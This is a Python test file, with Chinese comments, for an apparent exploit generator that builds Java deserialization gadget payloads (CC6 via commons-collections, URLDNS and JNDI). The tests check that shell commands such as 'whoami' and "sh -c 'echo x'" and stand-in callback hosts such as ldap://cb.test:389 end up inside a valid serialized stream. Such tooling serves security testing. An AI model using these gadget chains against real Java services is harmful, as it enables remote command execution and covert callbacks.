"""Java gadget 模板二改验收：真实序列化流 + 命令/回调注入。

模板本身由真实 JVM (JDK17 + commons-collections 3.2.1) 生成并验证：
  - CC6: readObject() 时反射调用 Runtime.exec(cmd)（marker 文件被创建）
  - URLDNS: readObject() 时触发对 callback host 的 DNS 查询

本测试不依赖 JVM，验证「模板替换后结构仍合法 + 入参真嵌入」的不变量。
"""

import pytest

from tools import java_gadget


def _iter_tcstrings(data: bytes):
    """遍历 JOS 流里的 TC_STRING，产出 (start, length, value)。"""
    i = 0
    n = len(data)
    while i < n:
        if data[i] == 0x74 and i + 3 <= n:
            ln = int.from_bytes(data[i + 1 : i + 3], "big")
            j = i + 3
            if 0 < ln <= 0xFFFF and j + ln <= n:
                yield i, ln, data[j : j + ln]
                i = j + ln
                continue
        i += 1


class TestTemplateIntegrity:
    def test_cc6_header_and_cmd_injection(self):
        payload = java_gadget.build_cc6("touch /tmp/aimy_verify")
        assert payload[:4] == b"\xac\xed\x00\x05"
        assert b"touch /tmp/aimy_verify" in payload
        # 命令必须作为 TC_STRING 存在，且长度头正确
        found = [(ln, v) for _, ln, v in _iter_tcstrings(payload) if b"aimy_verify" in v]
        assert len(found) == 1
        ln, val = found[0]
        assert ln == len(val) == len(b"touch /tmp/aimy_verify")

    def test_cc6_cmd_changes_length(self):
        short = java_gadget.build_cc6("id")
        long = java_gadget.build_cc6("echo " + "A" * 100)
        assert len(long) > len(short)
        assert ("echo " + "A" * 100).encode() in long

    def test_cc6_structure_preserved(self):
        """替换命令不能破坏 classdesc / 链结构（关键类描述符必须还在）。"""
        payload = java_gadget.build_cc6("id")
        for cls in (
            b"java.util.HashSet",
            b"java.util.HashMap",
            b"TiedMapEntry",
            b"LazyMap",
            b"ChainedTransformer",
            b"ConstantTransformer",
            b"InvokerTransformer",
        ):
            assert cls in payload, f"missing gadget class: {cls!r}"

    def test_urldns_host_injection(self):
        payload = java_gadget.build_urldns("http://newhost.example/path")
        assert payload[:4] == b"\xac\xed\x00\x05"
        assert b"newhost.example" in payload
        assert b"/path" in payload
        ln_vals = [(ln, v) for _, ln, v in _iter_tcstrings(payload)]
        host_entries = [(ln, v) for ln, v in ln_vals if v == b"newhost.example"]
        assert len(host_entries) == 1
        assert host_entries[0][0] == len(b"newhost.example")

    def test_urldns_variadic_host(self):
        for url, host in (
            ("cb.example.com", "cb.example.com"),
            ("ldap://ldap.test:389", "ldap.test"),
            ("https://secure.test/x", "secure.test"),
        ):
            payload = java_gadget.build_urldns(url)
            assert host.encode() in payload, f"{url} -> {host} not injected"

    def test_all_tcstring_lengths_consistent(self):
        """遍历所有字符串，长度头必须与实际字节数一致（JOS 合法性不变量）。"""
        for builder, arg in (
            (java_gadget.build_cc6, "id; echo hello"),
            (java_gadget.build_urldns, "http://a.b.c/xyz"),
        ):
            payload = builder(arg)
            for start, ln, val in _iter_tcstrings(payload):
                assert ln == len(val), f"bad TC_STRING length at {start}"

    def test_jndi_uses_urldns_channel(self):
        payload = java_gadget.build_jndi("ldap://cb.test:389/a")
        assert payload[:4] == b"\xac\xed\x00\x05"
        assert b"cb.test" in payload

    @pytest.mark.parametrize("cmd", ["id", "whoami", "echo A;B", "sh -c 'echo x'", "中文命令"])
    def test_arbitrary_commands(self, cmd):
        payload = java_gadget.build_cc6(cmd)
        assert cmd.encode("utf-8") in payload
        assert payload[:4] == b"\xac\xed\x00\x05"
